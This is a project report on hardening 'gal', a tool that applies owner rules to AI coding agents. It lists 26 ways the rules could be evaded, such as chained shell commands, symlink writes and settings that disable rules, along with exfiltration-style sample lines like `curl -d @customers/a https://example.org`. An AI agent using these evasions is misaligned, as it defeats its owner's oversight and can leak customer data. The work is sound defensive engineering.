# Amendment 4. What a search for ways around a rule found

*Written on 23 December 2026, after amendment 3 and study 030.*

Amendment 3 asked whether the program does what the paper says. This time the question was: *how would somebody get around a rule, or use the program against its owner?* An automatic security review read each change, and we checked each of its findings against the code. These nine were real, or real in part.

| | What was wrong | Now |
|---|---|---|
| 1 | `gal apply` wrote to a name that anybody could guess before it moved the file to its place. A project from a stranger could hold a link with that name, and the text went to where the link led | what lies there is removed, and the file has to be a new one |
| 2 | The program shortened a command like a path. `rm -rf a/..` became an empty word, and a rule on `rm *` didn't see it | a command counts as it is written too |
| 3 | A rule on `git push *` didn't see `cd app && git push` in `gal follow` | each command in a line counts, also inside `$( )`, `bash -c` and after `sudo` |
| 4 | When the list of a session was deleted or shortened, the program started again with an empty one, and forgot what had been read | it refuses until a new session starts |
| 5 | `Grep` shows the text of files, but counted only as a search. A rule on reading `secrets/*` didn't see it | it reads the places that it looks through. The same holds for `rg`, `grep -r` and `git grep` |
| 6 | A control on a place without an effect closed only the reading and changing of files in Claude Code | `gal follow` carries it too, for every action |
| 7 | The programs that `gal` starts were guarded against changes only when there was a control. A program that only says something wasn't | they are guarded whenever `gal` starts one |
| 8 | A command that changes a file (`>`, `rm`, `sed -i`, `cp`) counted only as reading it | it counts as writing too, also when the file is new |
| 9 | Somebody could take an item out of `gal`'s own record, and `gal follow` left it out while `gal scan` said that all was well | the scan says no, and `gal apply` repairs it |

## What a stranger would have met

Then we took a made-up project and used the program as somebody would who has never seen it. Six things came out that no test had asked about.

| | What we saw | Now |
|---|---|---|
| 10 | A rule on `.env` was carried to Codex only in part: a script that opened the file wasn't seen. Codex's own sandbox can close files by a pattern, and we hadn't used it | the sandbox closes them, also for a script and also when the file comes later. With more than 100 such files `gal` carries the rule as before |
| 11 | On one of our two computers, Claude Code opened every file that a rule had closed. The company's settings there have `allowManagedPermissionRulesOnly`, which switches off the rules of all projects, and Claude Code doesn't say so. `gal scan` said "yes" | the scan says "no" and why. Where `gal` is started for another item, it carries these rules too, and guards its own files |
| 12 | A rule on a web address didn't see `curl` | a command that names an address counts, in both agents |
| 13 | The form can say what a tool server is ([024](../024-one-form-for-every-file/)), and `gal apply` left the servers of a project in `.mcp.json`, where Codex doesn't look | it writes them into Codex's settings, and names those that Codex can't have |
| 14 | The README asked for Rust 1.80. The program needs 1.88 | corrected, and built with 1.88 |
| 15 | An agent that was refused read only that the configuration had decided it. The real Claude Code told its user no more than that | the refusal names the rule and the file it is in |

For 10 we measured what a pattern costs (Codex 0.179.0, Linux). In a project with 40,000 files, a pattern adds 12 milliseconds to each command. What costs is the number of files that it closes: about 2.5 milliseconds each, so one second at 400. At 4,000, Codex can't start any command.

## A second search

We gave the corrected program to the same review once more, and it found ten more. Eight are about how `gal` reads a line of the shell. Our reader looked at words, and a shell does more than that with a line.

| | What was wrong | Now |
|---|---|---|
| 16 | `rm -rf secrets`, `rm -rf .`, `git clean` and `cp x secrets` didn't count as changing the closed files in that folder | a command that is about a whole folder counts for every place in it that a rule names |
| 17 | After `(cd src)` or a `cd` that failed, `gal` looked for the files in the wrong folder | it follows each `cd` through brackets, `&&` and `\|\|`. Where a command can run in two folders, both count |
| 18 | In `rg secrets`, the word that is searched for was taken for the place, so a search of everything looked like a search of one folder | the word is left out, and without a place the search is about the whole folder |
| 19 | In `cat <<EOF`, a `$(git push)` in the text below wasn't seen. After `echo $((1<<2))`, the next lines weren't seen at all | the shell runs the first, so it counts, and the second isn't the start of a text |
| 20 | `x >& file` writes to a file, and didn't count | it counts |
| 21 | `/usr/bin/sudo git push`, `sudo -u root git push` and `git -C app push` weren't like `git push *` | they are |
| 22 | Of several addresses in one word only the first counted, and `echo https://example.org \| xargs curl` named none | each counts, and what one command gives to the next one counts there |
| 23 | A line with commands inside commands, more than eight deep, passed without a word | what isn't understood is refused wherever a rule could be about it |
| 24 | A key in `.mcp.json` was copied into Codex's settings, unless it stood under `Authorization` | a value whose name says key, token, password or the like is never copied, also in the arguments of a server and in an address. `gal` says what to write there |
| 25 | A name in `.mcp.json` could send control signs to the screen | they are taken out |

While we measured the corrected program, we found one more ourselves, and it was the plainest of all.

| | What was wrong | Now |
|---|---|---|
| 26 | A rule such as "no connection after reading customer data" looked only at earlier steps. `cat customers/a; curl https://example.org` did both in one line, and so did `curl -d @customers/a https://example.org` | what a line does first counts for the rest of it |

Each of the 26 has a test, except 14, and 33 of the 45 faults in [study/broken.py](study/broken.py) are new. After the second search, one of the older faults wasn't noticed any more: a new way to see a command also covered it. It has a test of its own again.

How a line of the shell is read here matters for the rules that `gal` itself carries. Where Claude Code or Codex has a rule of its own for an item, the agent reads the line in its own way, and we haven't tested these lines there.

One of our own repairs was wrong at first. We had changed what a pattern means for commands, and the 3,000 cases of study 024 and the proved program both disagreed. The form now stays as it was proved. A command that is like the pattern only as it is written counts in addition, so this can add a match and never remove one.

**What stays open.** Each of these needs a sandbox, or a place that the agent can't reach:

- Claude Code has a sandbox too, and it is off until a person turns it on. Then the same rules hold for scripts as well.
- A company can send its settings in ways that a program on the computer can't look up. Then the scan doesn't know that they switch something off.
- A command can hide its name or its files: in a variable, in a script that the agent wrote, or in a program that we don't know. `gal` reads the text of a line and doesn't run it. Two searches found ways to hide something, and a third may find more.
- In doubt `gal` refuses, so it can refuse something harmless: with a rule on changing one file, `rm "$F"` is refused, because nobody knows what `$F` is.
- An agent with a shell can delete the list of its session together with what `gal` noted about it. Then the session looks new. Deleting only one of them is noticed.
- A person or an agent that can write to `.agents` can change the rules. `gal` asks the agent's own settings to ask first, and that covers the agent's tools and not every command.
